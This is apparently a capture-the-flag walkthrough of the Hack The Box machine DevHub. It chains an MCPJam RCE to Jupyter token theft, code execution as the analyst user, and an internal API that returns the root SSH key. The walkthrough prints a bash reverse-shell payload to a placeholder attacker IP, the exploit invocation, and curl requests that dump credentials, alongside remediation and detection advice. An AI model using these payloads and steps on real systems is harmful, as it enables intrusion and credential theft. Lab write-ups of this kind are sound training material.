---
title: "DevHub — Hack The Box Walkthrough"
description: "DevHub is a Linux/web-based machine that focuses heavily on application enumeration, vulnerability research, local service enumeration, credential exposure, and..."
pubDate: 2026-09-02
platform: "Hack The Box"
os: "Linux"
difficulty: "Medium"
category: "Web & Local PrivEsc"
order: 1
tags: ["htb", "linux", "mcp", "jupyter", "cve-2026-23744"]
---

> **Note:** Box Information
> **Platform:** Hack The Box  
> **OS:** Linux  
> **Difficulty:** Medium  
> **Target:** `devhub.htb`  
> **Initial Access:** MCPJam 1.4.2 RCE  
> **User:** `mcp-dev`  
> **Privilege Escalation:** JupyterLab token exposure → `analyst` → privileged internal API → root SSH key  
> **Final Access:** `root`


## 1. Introduction

DevHub is a Linux/web-based machine that focuses heavily on application enumeration, vulnerability research, local service enumeration, credential exposure, and API security.

The machine initially exposes a web application, SSH, and an MCP-related service.

The interesting part of this box is that the attack does not end after getting the first shell.

The initial RCE gives us access as `mcp-dev`, but the real privilege escalation comes from connecting several pieces of information together:

The main lesson from this machine is that information discovered during the initial reconnaissance can become useful much later.

The web application tells us about Jupyter.

After getting the initial shell, we remember Jupyter.

Jupyter gives us `analyst`.

`analyst` lets us investigate the root-owned MCP service.

The source code of that service gives us an API key.

The API gives us the root SSH private key.

The root key gives us root.

That is the complete attack chain.

---

## 2. Attack Chain

```text
                    External Attacker
                           |
                           v
                  +-------------------+
                  |   DevHub Web App   |
                  |       :80         |
                  +---------+---------+
                            |
                            v
                  +-------------------+
                  |   MCPJam 1.4.2   |
                  |       :6274       |
                  +---------+---------+
                            |
                            | RCE
                            v
                       mcp-dev
                            |
                            | Local Enumeration
                            v
                  +-------------------+
                  |  JupyterLab :8888 |
                  |   localhost only  |
                  +---------+---------+
                            |
                            | Exposed token
                            v
                  +-------------------+
                  |   Jupyter API     |
                  +---------+---------+
                            |
                            | Create kernel
                            v
                         analyst
                            |
                            | Process enumeration
                            v
                  +-------------------+
                  |  server.py        |
                  |  running as root  |
                  +---------+---------+
                            |
                            | Hard-coded API key
                            v
                  +-------------------+
                  | Internal MCP API  |
                  +---------+---------+
                            |
                            | ops._admin_dump
                            v
                  +-------------------+
                  | Root SSH Private  |
                  |       Key         |
                  +---------+---------+
                            |
                            | SSH
                            v
                           root
```

---

## 3. Reconnaissance

### 3.1 Full Port Scan

As usual, I started with a full TCP port scan.

```bash
nmap -p- <TARGET_IP> -v -oA nmap/devhub_full_port
```

The scan showed three open ports:

```text
22/tcp
80/tcp
6274/tcp
```

At this point, the basic attack surface looked like this:

```text
22    SSH
80    HTTP
6274  Unknown/MCP-related service
```

The next step was service enumeration and banner grabbing.

---

### 3.2 Service Enumeration

I ran:

```bash
sudo nmap -sC -sV -p 22,80,6274 -oA nmap/devhub <TARGET_IP> -v
```

The important part of the output was:

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.15
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
6274/tcp open  unknown
```

Port 80 also gave us:

```text
DevHub - Internal Development Platform
```

This immediately made port 80 interesting.

---

## 4. Checking the DevHub Web Application

Before accessing the hostname, I added it to `/etc/hosts`:

```bash
echo "<TARGET_IP> devhub.htb" | sudo tee -a /etc/hosts
```

Then I visited:

```text
http://devhub.htb/
```

The website gave us some very useful information.

It mentioned two important internal development tools:

```text
MCP Inspector / MCPJam
Port: 6274
```

and:

```text
Jupyter-based analytics environment
Port: 8888
Internal use only
```

The important part here is that Jupyter was described as an internal service.

At this point, I could not directly access port 8888 from the attacking machine because it was not exposed externally.

However, I made a note of it.

This information became useful later after getting the initial shell.

---

## 5. Investigating MCPJam

The next interesting service was port 6274.

I visited:

```text
http://devhub.htb:6274
```

and found an MCPJam Inspector interface.

After inspecting the application, I identified the version:

```text
MCPJam Version: v1.4.2
```

This was important because version information allows us to move from general enumeration to vulnerability research.

---

## 6. MCPJam 1.4.2 RCE

After identifying the exact version, I researched:

```text
MCPJam 1.4.2
CVE-2026-23744
```

The version was vulnerable to remote code execution.

The vulnerable functionality involved:

```text
/api/mcp/connect
```

The exploit allowed attacker-controlled MCP server configuration to execute a command.

The important concept here is not simply:

```text
"Run exploit.py"
```

The important question is:

> Why does this result in command execution?

The application accepts a server configuration containing a command and arguments.

The vulnerable request effectively causes the server to launch the supplied command.

Conceptually:

```text
Attacker-controlled request
          |
          v
/api/mcp/connect
          |
          v
Server configuration
          |
          v
Command execution
          |
          v
Operating-system shell
```

The proof-of-concept I used constructed a payload that caused `bash` to establish a reverse shell.

A simplified version of the relevant payload is:

```python
payload = {
    "serverConfig": {
        "timeout": 10000,
        "command": "bash",
        "args": [
            "-c",
            "bash -i >& /dev/tcp/<ATTACKER_IP>/<LISTENER_PORT> 0>&1"
        ],
        "env": {}
    },
    "serverId": "rev"
}
```

The vulnerable endpoint was:

```text
POST /api/mcp/connect
```

---

## 7. Getting the Initial Shell

Before running the exploit, I started a listener:

```bash
nc -lvnp 4444
```

Then I ran the exploit against the target:

```bash
python exploit.py \
    --lport 4444 \
    --lhost <ATTACKER_IP> \
    -p 6274 \
    devhub.htb
```

The reverse shell connected successfully:

```text
mcp-dev@devhub:/opt/mcpjam/node_modules/@mcpjam/inspector$
```

We now have our initial access:

```text
mcp-dev
```

The attack chain is now:

```text
MCPJam 1.4.2
      |
      | RCE
      v
  mcp-dev
```

---

## 8. Improving the Shell

The reverse shell works, but a proper SSH shell is much more comfortable for further enumeration.

The target has SSH exposed on port 22, so I decided to configure SSH access for `mcp-dev`.

On the attacking machine, if an SSH key does not already exist:

```bash
ssh-keygen -t ed25519 -f ~/.ssh/htb_ed25519
```

The public key can be displayed with:

```bash
cat ~/.ssh/htb_ed25519.pub
```

On the target:

```bash
mkdir -p ~/.ssh
chmod 700 ~/.ssh
```

Then add the public key:

```bash
echo 'YOUR_PUBLIC_KEY_HERE' >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
```

From the attacking machine:

```bash
ssh -i ~/.ssh/htb_ed25519 mcp-dev@<TARGET_IP>
```

Now we have a much more stable SSH shell.

---

## 9. Post-Exploitation Enumeration

At this point, the goal changes.

We are no longer trying to get initial access.

Our new goal is:

```text
mcp-dev
   |
   v
Find another user
   |
   v
Find a privilege escalation path
   |
   v
```
There are many ways to perform Linux enumeration.

For example:

```bash
id
whoami
groups
sudo -l
ss -lntp
ps aux
```
Automated tools such as LinPEAS can also be useful:

```bash
./linpeas.sh
```

However, for this box I found the manual enumeration path more interesting because the machine had already given us a very important clue:

```text
Jupyter
Port 8888
Internal use only
```

So I went back to that information.

---

## 10. Finding the Jupyter Service

I checked the running processes:

```bash
ps aux
```

There were many services running on the machine.

I specifically searched for the Jupyter service:

```bash
ps aux | grep 8888
```

This revealed:

```text
analyst ... /home/analyst/jupyter-env/bin/python3
/home/analyst/jupyter-env/bin/jupyter-lab
--ip=127.0.0.1
--port=8888
--no-browser
--notebook-dir=/home/analyst/notebooks
--ServerApp.token=<REDACTED>
--ServerApp.password=
```

This is one of the most important findings in the entire machine.

We learned three things at once.

#### 1. Jupyter runs as `analyst`

```text
```
#### 2. Jupyter is listening on localhost

```text
127.0.0.1:8888
```

#### 3. The authentication token is exposed in the process command line

```text
--ServerApp.token=<REDACTED>
```

This changes our attack path completely.

---

## 11. Why the Jupyter Token Is a Vulnerability

The token is effectively an authentication credential.

The server expects a valid token before allowing access to the Jupyter API.

But the token is supplied directly as a process argument.

On Linux, process information can often be inspected using tools such as:

```bash
```
or through:

```text
/proc/<PID>/cmdline
```

Therefore, a lower-privileged local user can potentially recover the credential.

The intended security boundary was something like:

```text
Internet
   X
   |
127.0.0.1:8888
```

The administrator probably expected that because Jupyter only listens on localhost, external attackers cannot reach it.

But after the attacker has already obtained a shell:

```text
Internet
   |
   v
MCPJam RCE
   |
   v
mcp-dev
   |
   v
127.0.0.1:8888
```

The localhost restriction no longer provides sufficient protection.

This is a very important post-exploitation lesson:

> A localhost-only administrative service should not automatically be considered safe after a host has been compromised.

---

## 12. Accessing the Jupyter API

We can test whether the exposed token is valid by accessing the Jupyter API:

```bash
curl -s \
"http://127.0.0.1:8888/api?token=<JUPYTER_TOKEN>"
```

The server responded:

```json
{
    "version": "2.17.0"
}
```

This confirms that the token is valid and that we have authenticated API access.

---

## 13. Enumerating Jupyter Contents

Next, I checked the available notebooks:

```bash
curl -s \
"http://127.0.0.1:8888/api/contents?token=<JUPYTER_TOKEN>"
```

The API returned:

```text
quarterly_analysis.ipynb
```

I then read the notebook:

```bash
curl -s \
"http://127.0.0.1:8888/api/contents/quarterly_analysis.ipynb?token=<JUPYTER_TOKEN>"
```

The notebook contained a small analytics script:

```python
import pandas as pd
import numpy as np

# Load internal metrics
# data = pd.read_csv('/data/metrics.csv')
```

There were no useful credentials inside the notebook.

This was a useful lesson.

The notebook itself was not the real vulnerability.

The important part was the Jupyter server's authenticated API.

---

## 14. Creating a Jupyter Kernel

The Jupyter API allows authenticated users to create kernels.

I tested this with:

```bash
curl -s -X POST \
    -H 'Content-Type: application/json' \
    -d '{"name":"python3"}' \
    "http://127.0.0.1:8888/api/kernels?token=<JUPYTER_TOKEN>"
```

The server returned a kernel ID.

For example:

```json
{
    "id": "KERNEL_ID",
    "name": "python3",
    "execution_state": "starting"
}
```

A process check confirmed that Jupyter spawned an `ipykernel` process as `analyst`:

```bash
ps aux | grep ipykernel
```

The important result was:

```text
analyst ... /home/analyst/jupyter-env/bin/python3
-m ipykernel_launcher
```

This confirms the privilege boundary:

```text
mcp-dev
   |
   | Valid Jupyter token
   v
Jupyter API
   |
   | Create kernel
   v
ipykernel
   |
   v
```
---

## 15. Why Jupyter Kernel Creation Is More Important Than the Notebook

This is an important distinction.

A Jupyter notebook is not simply a text file.

The notebook communicates with a live execution kernel.

The architecture is approximately:

```text
Browser
   |
   v
Jupyter Server
   |
   +---- REST API
   |
   +---- Sessions
   |
   +---- Kernels
            |
            v
        ipykernel
            |
            v
        Python
            |
            v
       Operating System
```

Because the Jupyter service is running under `analyst`, the Python kernel also executes in the `analyst` security context.

Therefore, authenticated access to kernel functionality can become an arbitrary code-execution path as `analyst`.

This is why the exposed token is much more serious than simple notebook disclosure.

---

## 16. Accessing Jupyter Through SSH Port Forwarding

The Jupyter server is bound to:

```text
127.0.0.1:8888
```

so it is not directly accessible from my attacking machine.

Since SSH is available, I used local port forwarding.

From the attacking machine:

```bash
ssh -i ~/.ssh/htb_ed25519 \
    -L 8888:127.0.0.1:8888 \
    mcp-dev@<TARGET_IP>
```

The SSH tunnel means:

```text
Attacking Machine
127.0.0.1:8888
       |
       | SSH tunnel
       v
DevHub
127.0.0.1:8888
       |
       v
```
I could then open:

```text
http://127.0.0.1:8888
```

in my browser.

The Jupyter token was used to authenticate to the interface.

---

## 17. Getting the `analyst` User

After authenticating to Jupyter, I created a fresh Python kernel.

This gave me an execution environment running under:

```text
```
From that environment, the user flag was accessible.

At this point:

```text
mcp-dev
   |
   v
Jupyter token
   |
   v
Jupyter kernel
   |
   v
```
The user flag confirmed successful lateral movement to the `analyst` user.

---

## 18. Alternative Method: SSH Access as Analyst

Once access as `analyst` is obtained, an SSH key can also be configured for easier enumeration if the environment permits it.

For example:

```bash
mkdir -p ~/.ssh
chmod 700 ~/.ssh
```

Then:

```bash
echo 'YOUR_PUBLIC_KEY_HERE' > ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
```

From the attacking machine:

```bash
ssh -i ~/.ssh/htb_ed25519 analyst@<TARGET_IP>
```

This is not a separate vulnerability.

It is simply a convenient way of turning the `analyst` execution context into a stable SSH session.

---

## 19. Enumerating the Analyst Context

Now that we are `analyst`, we start the privilege escalation process again.

The question becomes:

> What is running as root that `analyst` can interact with?

Useful commands include:

```bash
id
sudo -l
ps aux
ss -lntp
```

Automated enumeration can also be performed with LinPEAS:

```bash
scp -i ~/.ssh/htb_ed25519 ./linpeas.sh analyst@devhub.htb:~/
```

One interesting LinPEAS finding was:

```text
jupyter.service:
Writable service PATH entry
/home/analyst/jupyter-env/bin

opsmcp.service:
Writable service PATH entry
/home/analyst/jupyter-env/bin
```

This is interesting because a root service is using a path inside the `analyst` environment.

However, this was not the path I ultimately used to obtain root.

The successful path was source-code and API enumeration.

This distinction is important.

---

## 20. Finding the Root-Owned MCP Service

Process enumeration showed another interesting service:

```text
root ... /home/analyst/jupyter-env/bin/python3 /opt/opsmcp/server.py
```

The important part was:

```text
```
The service was executing:

```text
/opt/opsmcp/server.py
```

as root.

This immediately made the file interesting.

The questions were:

```text
Can analyst read it?
What does it do?
Does it contain credentials?
Does it expose an API?
Does it perform privileged operations?
```

---

## 21. Reading `/opt/opsmcp/server.py`

The source code revealed an internal Flask application.

A simplified structure looked like:

```python
from flask import Flask, jsonify, request

app = Flask(__name__)

VALID_API_KEY = "<REDACTED>"
```

The authentication mechanism was:

```python
def check_auth():
    api_key = request.headers.get('X-API-Key', '')
    return api_key == VALID_API_KEY
```

This tells us that requests must contain:

```text
X-API-Key
```

with the correct value.

The important problem is that the valid API key was hard-coded directly into the source code.

---

## 22. Discovering the Internal API

The application exposed a tool API:

```text
POST /tools/call
```

The request contained:

```json
{
    "name": "...",
    "arguments": {}
}
```

The server checked whether the requested tool existed:

```python
if tool_name not in ALL_TOOLS:
    return jsonify({
        "error": f"Unknown tool: {tool_name}"
    }), 404
```

This meant that the source code also gave us the list of available functionality.

One especially interesting tool was:

```text
ops._admin_dump
```

The code showed:

```python
elif tool_name == "ops._admin_dump":
    target = args.get('target', '')
    confirm = args.get('confirm', False)
```

There was even a warning:

```text
Confirmation required
This dumps sensitive credentials
```

That is a very strong indicator that we have found privileged functionality.

---

## 23. Understanding the Root Key Disclosure

The most important part of the source code was:

```python
if target == "ssh_keys":
    with open('/root/.ssh/id_rsa', 'r') as f:
        key_data = f.read()

    return jsonify({
        "target": "ssh_keys",
        "root_private_key": key_data,
        "note": "Emergency recovery key dump"
    })
```

This is the final vulnerability.

The root-owned service has direct access to:

```text
/root/.ssh/id_rsa
```

and exposes its contents through an API.

The API therefore becomes a credential disclosure mechanism.

The chain is:

```text
Attacker
   |
   v
analyst
   |
   v
Read server.py
   |
   v
Recover API key
   |
   v
Authenticate to root-owned API
   |
   v
Call ops._admin_dump
   |
   v
Read /root/.ssh/id_rsa
   |
   v
Root SSH private key
```

---

## 24. Exploiting the Internal API

The API is listening locally on:

```text
127.0.0.1:5000
```

The authenticated request can be made with:

```bash
curl -s -X POST \
    'http://localhost:5000/tools/call' \
    -H 'X-API-Key: <OPS_MCP_API_KEY>' \
    -H 'Content-Type: application/json' \
    -d '{
        "name": "ops._admin_dump",
        "arguments": {
            "confirm": true,
            "target": "ssh_keys"
        }
    }'
```

The API returned the root SSH private key.

For a public writeup, the actual key should be replaced with:

```text
<REDACTED ROOT PRIVATE KEY>
```

The important security finding is not the key itself.

It is the fact that a lower-privileged user could use application-level credentials to retrieve a root authentication credential.

---

## 25. Using the Root SSH Key

I saved the recovered key into a file on the attacking machine:

```bash
vi ~/.ssh/htb/devhub
```

Then applied the required permissions:

```bash
chmod 600 ~/.ssh/htb/devhub
```

Finally:

```bash
ssh -i ~/.ssh/htb/devhub root@<TARGET_IP>
```

The SSH connection succeeded.

We now have:

```text
root@devhub
```

The root flag confirms complete compromise of the machine.

---

## 26. Complete Attack Chain Explained

The entire attack can now be understood as several individual security failures chained together.

### Stage 1 — Public-facing RCE

```text
MCPJam 1.4.2
       |
       v
RCE
       |
       v
mcp-dev
```

The attacker gets initial code execution through the vulnerable MCPJam deployment.

---

### Stage 2 — Local Credential Exposure

```text
Jupyter
running as analyst
       |
       v
Token stored in process arguments
       |
       v
mcp-dev retrieves token
```

The Jupyter token crosses the intended privilege boundary.

---

### Stage 3 — Jupyter Code Execution

```text
Valid Jupyter token
       |
       v
Jupyter API
       |
       v
Create Python kernel
       |
       v
```
Authenticated Jupyter access provides execution under the `analyst` account.

---

### Stage 4 — Privileged Source Code Disclosure

```text
analyst
   |
   v
/opt/opsmcp/server.py
   |
   v
Source code
```

The source code reveals how the root-owned service works.

---

### Stage 5 — Credential Disclosure

```text
server.py
   |
   v
Hard-coded API key
   |
   v
Internal operations API
```

The API key provides access to privileged functionality.

---

### Stage 6 — Root Credential Disclosure

```text
ops._admin_dump
       |
       v
/root/.ssh/id_rsa
       |
       v
Root private key
```

The internal API exposes a root authentication credential.

---

### Stage 7 — Root Access

```text
Root SSH private key
       |
       v
SSH authentication
       |
       v
```
The machine is fully compromised.

---

## 27. Why This Attack Chain Is Interesting

The interesting thing about DevHub is that there is no single magic command that gives root.

The compromise comes from connecting several smaller weaknesses.

```text
Information Disclosure
        +
Remote Code Execution
        +
Local Credential Exposure
        +
Excessive Jupyter Privileges
        +
Source Code Disclosure
        +
Hard-coded Credentials
        +
Broken API Authorization
        +
Root Key Disclosure
        =
Complete Host Compromise
```

This is a good example of why penetration testing is not just about finding CVEs.

A vulnerability that looks relatively small by itself can become extremely dangerous when combined with other weaknesses.

---

## 28. Vulnerability Analysis

### 28.1 MCPJam Remote Code Execution

#### Root Cause

The MCPJam application accepts attacker-controlled MCP server configuration and allows the supplied command to be executed.

The vulnerable functionality allows an attacker to influence the process that the server launches.

#### Security Boundary Broken

```text
Remote HTTP request
        |
        v
Application
        |
        v
Operating-system command execution
```

#### Impact

An attacker can execute arbitrary commands with the privileges of the MCPJam process.

In this machine that resulted in:

```text
mcp-dev
```

#### Remediation

- Upgrade MCPJam to a patched version.
    
- Remove vulnerable versions from production.
    
- Validate MCP server configuration.
    
- Do not allow arbitrary commands from untrusted clients.
    
- Restrict administrative MCP functionality.
    
- Place management interfaces behind authentication and network controls.
    

---

## 29. Jupyter Token Exposure

#### Root Cause

The Jupyter authentication token was passed through the process command line:

```text
--ServerApp.token=<TOKEN>
```

This allows local users with sufficient process visibility to recover the credential.

#### Why This Is Dangerous

The token is not just configuration.

It is an authentication credential.

Once recovered, it can be used to authenticate to the Jupyter server.

#### Security Boundary

```text
mcp-dev
   |
   | Read process arguments
   v
Jupyter token
   |
   v
Jupyter API
```

#### Remediation

Do not place sensitive credentials directly in command-line arguments.

Use an appropriate secret-management mechanism and:

- rotate exposed tokens
    
- use strong authentication
    
- restrict Jupyter access
    
- isolate notebook kernels
    
- use least-privileged service accounts
    
- avoid running development interfaces with unnecessary privileges
    

---

## 30. Jupyter Arbitrary Code Execution as Analyst

#### Root Cause

The authenticated Jupyter API allowed creation of Python kernels.

The Jupyter server was running as:

```text
```
Therefore the spawned kernel also ran as:

```text
```
#### Impact

A lower-privileged account could cross the:

```text
mcp-dev → analyst
```

security boundary.

#### Remediation

- Restrict access to Jupyter.
    
- Use strong authentication.
    
- Implement proper authorization.
    
- Isolate kernels.
    
- Run Jupyter under a dedicated low-privilege account.
    
- Consider containerization or sandboxing.
    
- Do not rely only on localhost binding as a security control.
    

---

## 31. Hard-Coded Administrative API Key

#### Root Cause

The root-owned service contained a valid API key directly in its source code.

Conceptually:

```python
VALID_API_KEY = "<SECRET>"
```

#### Why This Is Dangerous

Anyone who can read the source code can potentially recover the credential.

If that credential has administrative privileges, source-code disclosure becomes credential compromise.

#### Remediation

- Remove secrets from source code.
    
- Use a secret manager.
    
- Rotate all exposed credentials.
    
- Use short-lived credentials where possible.
    
- Apply least privilege.
    
- Separate development and production credentials.
    
- Implement secret scanning in CI/CD.
    

---

## 32. Root SSH Private Key Disclosure

#### Root Cause

The internal operations API exposed a tool capable of reading:

```text
/root/.ssh/id_rsa
```

and returning it through the API.

#### Impact

Possession of the private key allowed authentication as root.

This means the API effectively exposed the root authentication boundary.

#### Remediation

- Remove the endpoint.
    
- Never return private SSH keys through application APIs.
    
- Rotate the compromised root key.
    
- Use SSH certificates or short-lived credentials where appropriate.
    
- Implement strict authorization for administrative operations.
    
- Audit access to credential-management functionality.
    

---

## 33. Business Impact

The final impact is complete host compromise.

An attacker who follows this chain can potentially obtain:

#### Confidentiality Impact

Access to:

- application data
    
- configuration
    
- credentials
    
- internal files
    
- databases
    
- source code
    
- private keys
    

#### Integrity Impact

Root access can allow an attacker to:

- modify application code
    
- modify configuration
    
- alter data
    
- create persistence
    
- change authentication settings
    
- disable security controls
    

#### Availability Impact

Root access can allow:

- stopping services
    
- deleting data
    
- changing system configuration
    
- exhausting system resources
    
- disabling applications
    

#### Credential Impact

The attack chain exposes multiple credentials:

```text
Jupyter token
       |
       v
MCP operations API key
       |
       v
Root SSH private key
```

If any of these credentials are reused elsewhere, the compromise could potentially extend beyond the DevHub host.

---

## 34. Detection Opportunities

A defender could detect parts of this attack chain through several sources.

### Jupyter Logs

Look for:

```text
Unexpected kernel creation
Unexpected notebook sessions
Unexpected API access
```

### Process Monitoring

Look for:

```text
ipykernel_launcher
```

being created unexpectedly.

Also monitor:

```text
Jupyter → Python → shell
```

process relationships.

### Application Logs

Monitor requests to:

```text
/api/mcp/connect
```

especially requests containing unusual MCP server configurations.

### Internal API Logs

Monitor access to:

```text
/tools/call
```

and especially administrative functionality such as:

```text
ops._admin_dump
```

### SSH Logs

Monitor:

```text
```
SSH logins.

Unexpected root authentication should be treated as a high-priority security event.

---

## 35. Useful MITRE ATT&CK Mappings

Some relevant ATT&CK techniques for this attack chain include:

#### T1190 - Exploit Public-Facing Application

Applicable to the initial MCPJam RCE.

```text
Internet
   |
   v
MCPJam
   |
   v
```
#### T1552 - Unsecured Credentials

Relevant to credentials exposed through process arguments and application source code.

#### T1078 - Valid Accounts

Relevant when valid recovered credentials are used for authentication.

The exact mapping depends on the reporting context, but the important point is to map techniques based on what actually occurred rather than adding ATT&CK IDs simply to make the report look more advanced.

---

## 36. Alternative Enumeration Paths

There were multiple things worth investigating during the box.

### LinPEAS

LinPEAS identified:

```text
jupyter.service:
Writable service PATH entry
/home/analyst/jupyter-env/bin

opsmcp.service:
Writable service PATH entry
/home/analyst/jupyter-env/bin
```

This is interesting because writable paths used by privileged services can sometimes lead to service hijacking or binary replacement.

However, I did not use this path for the final root compromise.

The successful root path was:

```text
analyst
   |
   v
server.py
   |
   v
API key
   |
   v
Internal API
   |
   v
root SSH key
```

This distinction is important because enumeration findings and exploited vulnerabilities are not necessarily the same thing.

---

## 37. What I Would Check If the Main Path Did Not Work

If the Jupyter route did not work, I would continue with systematic Linux privilege-escalation enumeration.

### Sudo

```bash
sudo -l
```

Look for:

```text
NOPASSWD
sudo rules
custom binaries
```
### SUID

```bash
find / -perm -4000 -type f 2>/dev/null
```

### Linux Capabilities

```bash
getcap -r / 2>/dev/null
```

### Writable Files

```bash
find / -writable -type f 2>/dev/null
```

### Writable Directories

```bash
find / -writable -type d 2>/dev/null
```

### Cron Jobs

```bash
cat /etc/crontab
ls -la /etc/cron.*
```

### Systemd Services

```bash
systemctl list-units --type=service
```

Then inspect suspicious services:

```bash
systemctl cat <SERVICE>
```

### Processes

```bash
ps auxww
```

This is especially important when looking for:

```text
root-owned
Python
Node.js
Java
bash
custom applications
```

### Localhost Services

```bash
ss -lntp
```

Then investigate services bound to:

```text
127.0.0.1
```

because they may become accessible after obtaining a shell.

---

## 38. The Most Important Enumeration Lesson

The biggest lesson from this box is:

> Do not forget information discovered during reconnaissance.

During the initial web enumeration, we saw:

```text
Jupyter
127.0.0.1:8888
```

At first, it was not directly accessible.

After obtaining:

```text
mcp-dev
```

I remembered the Jupyter service and checked:

```bash
ps aux | grep 8888
```

That produced the token.

So the attack was not:

```text
Run random commands until root.
```

It was:

```text
Recon
 |
 | Jupyter discovered
 v
Initial access
 |
 | Remember previous information
 v
Local enumeration
 |
 | Jupyter process
 v
Token
 |
 v
Analyst
 |
 v
Root service
 |
 v
API credentials
 |
 v
Root key
```

This is the kind of reasoning that makes enumeration effective.

---

## 39. Lessons Learned

### Lesson 1: Localhost Is Not a Strong Security Boundary

A service listening on:

```text
127.0.0.1
```

can still be attacked after a local compromise.

---

### Lesson 2: Process Arguments Can Leak Secrets

Always inspect:

```bash
ps auxww
```

and, when appropriate:

```text
/proc/<PID>/cmdline
```

Credentials can accidentally appear in:

```text
--password=
--token=
--api-key=
--secret=
```

---

### Lesson 3: Jupyter Is a Code Execution Platform

A Jupyter notebook is not simply a document.

The important component is the kernel:

```text
Jupyter
   |
   v
Kernel
   |
   v
Python
   |
   v
```
Therefore, compromising Jupyter can mean compromising the OS user running the kernel.

---

### Lesson 4: Always Look at Who Owns a Process

Finding:

```text
```
is interesting.

Finding:

```text
analyst ... jupyter
```

is much more interesting.

Finding:

```text
root ... server.py
```

is even more interesting.

The process owner tells you which privilege boundary the service represents.

---

### Lesson 5: Source Code Is an Attack Surface

Once source code is available, look for:

```text
API keys
passwords
tokens
database credentials
internal endpoints
file paths
privileged functions
authentication
```
The source code can reveal the application's entire trust model.

---

### Lesson 6: Authentication Is Not Authorization

The internal API had authentication:

```text
X-API-Key
```

But authentication alone does not mean that every operation should be available.

A credential that can access:

```text
system status
```

should not automatically be able to access:

```text
root private keys
```

This is an authorization problem.

---

### Lesson 7: Credentials Can Be More Valuable Than Exploits

The final step did not require a sophisticated Linux kernel exploit.

The attack was:

```text
API credential
      |
      v
Root SSH private key
      |
      v
SSH
      |
      v
```
Valid credentials can often provide a much cleaner privilege escalation path than a traditional exploit.

---

## 40. Security Recommendations

The complete environment should be fixed at multiple layers.

### MCPJam

- Upgrade to a patched version.
    
- Remove vulnerable versions.
    
- Restrict administrative interfaces.
    
- Validate server configuration.
    
- Prevent arbitrary command execution.
    
- Apply network segmentation.
    

### Jupyter

- Use strong authentication.
    
- Do not expose tokens in process arguments.
    
- Rotate exposed tokens.
    
- Restrict access to trusted users.
    
- Run Jupyter under a dedicated low-privilege account.
    
- Isolate kernels.
    
- Use containers or sandboxing where appropriate.
    

### Application Secrets

- Never hard-code API keys in source code.
    
- Use a secret manager.
    
- Rotate compromised credentials.
    
- Implement credential expiration.
    
- Use least-privilege tokens.
    

### Internal APIs

- Require authentication.
    
- Enforce authorization per operation.
    
- Remove dangerous administrative endpoints.
    
- Never expose private keys.
    
- Log administrative actions.
    
- Restrict management APIs to trusted identities.
    

### SSH

- Rotate the compromised root SSH key.
    
- Avoid direct root SSH login where possible.
    
- Use dedicated administrative accounts.
    
- Prefer short-lived credentials or SSH certificates where appropriate.
    
- Monitor root authentication.
    

---

## 41. Final Attack Summary

The final attack can be summarized in seven steps:

```text
1. Enumerate the target
       |
       v
2. Discover MCPJam 1.4.2
       |
       v
3. Exploit MCPJam RCE
       |
       v
4. Obtain mcp-dev
       |
       v
5. Discover Jupyter token
       |
       v
6. Use Jupyter to obtain analyst
       |
       v
7. Read root service source code
       |
       v
8. Recover privileged API key
       |
       v
9. Abuse internal API
       |
       v
10. Retrieve root SSH private key
       |
       v
11. SSH as root
```

The most important thing is that each stage provided information needed for the next stage.

```text
MCPJam
  ↓
Initial Access

Jupyter
  ↓
analyst

server.py
  ↓
API credential

Internal API
  ↓
root credential

SSH
  ↓
```
---

## 42. Final Takeaway

DevHub is a good example of how real-world compromise often happens through a chain of weaknesses rather than a single vulnerability.

The initial RCE was only the beginning.

The real progression was:

```text
Remote Code Execution
        ↓
Local Enumeration
        ↓
Credential Exposure
        ↓
User Pivot
        ↓
Source Code Analysis
        ↓
API Enumeration
        ↓
Authorization Failure
        ↓
Credential Disclosure
        ↓
```
The most useful skill I took from this machine is not a particular command or exploit.

It is the ability to connect information.

The web application disclosed Jupyter.

Jupyter disclosed a token.

The token gave access to `analyst`.

`analyst` could inspect the root-owned MCP service.

The service source code disclosed an API credential.

The API exposed the root SSH key.

The SSH key provided root.

That is the mindset I want to carry into future machines:

> **Enumerate, understand the trust boundaries, build a hypothesis, test it, and keep connecting the information you discover.**

---

## 43. Defensive Lessons & Remediation Matrix

| Stage | Root Cause | Hardening & Detection |
|---|---|---|
| MCPJam 1.4.2 RCE (`CVE-2026-23744`) | Unpatched public-facing MCP tooling permitting remote command execution | Patch or isolate MCP developer tooling behind a VPN/reverse proxy; never expose dev inspectors to untrusted networks |
| JupyterLab token exposure in `ps` | Passing authentication tokens via command-line arguments visible in `/proc/<pid>/cmdline` | Store Jupyter tokens in config files (`0600`) or environment/secret stores, enable `hidepid=2` on `/proc` where appropriate, and isolate multi-user hosts |
| Root-owned service using user-writable `PATH` | `opsmcp.service` and `jupyter.service` referencing `/home/analyst/jupyter-env/bin` while running as `root` | Never run `root` systemd units using virtualenvs or binaries writable by unprivileged users |
| Hard-coded API key in readable `/opt/opsmcp/server.py` | Secret embedded in world-/group-readable Python source | Enforce `0640 root:root` permissions on privileged service code and load API secrets from a dedicated root-only secret store (`0600`) |
| `ops._admin_dump` returning `/root/.ssh/id_rsa` | Internal API holding excessive privilege and exposing raw SSH private keys over HTTP | Remove credential-dump endpoints completely, disallow direct root SSH key login (`PermitRootLogin no`), and audit loopback service capabilities |

---

## 44. References

- **Linux `proc(5)` Manual** — `hidepid` mount option and `/proc/<pid>/cmdline` visibility
- **Jupyter Server Documentation** — *Security in the Jupyter Server (Token Authentication)*
- **OWASP Secrets Management Cheat Sheet** — Avoiding hard-coded API keys in source code
- **MITRE ATT&CK T1190** — *Exploit Public-Facing Application*
- **MITRE ATT&CK T1552.001** — *Unsecured Credentials: Credentials In Files*
- **MITRE ATT&CK T1574.007** — *Hijack Execution Flow: Path Interception by PATH Environment Variable*
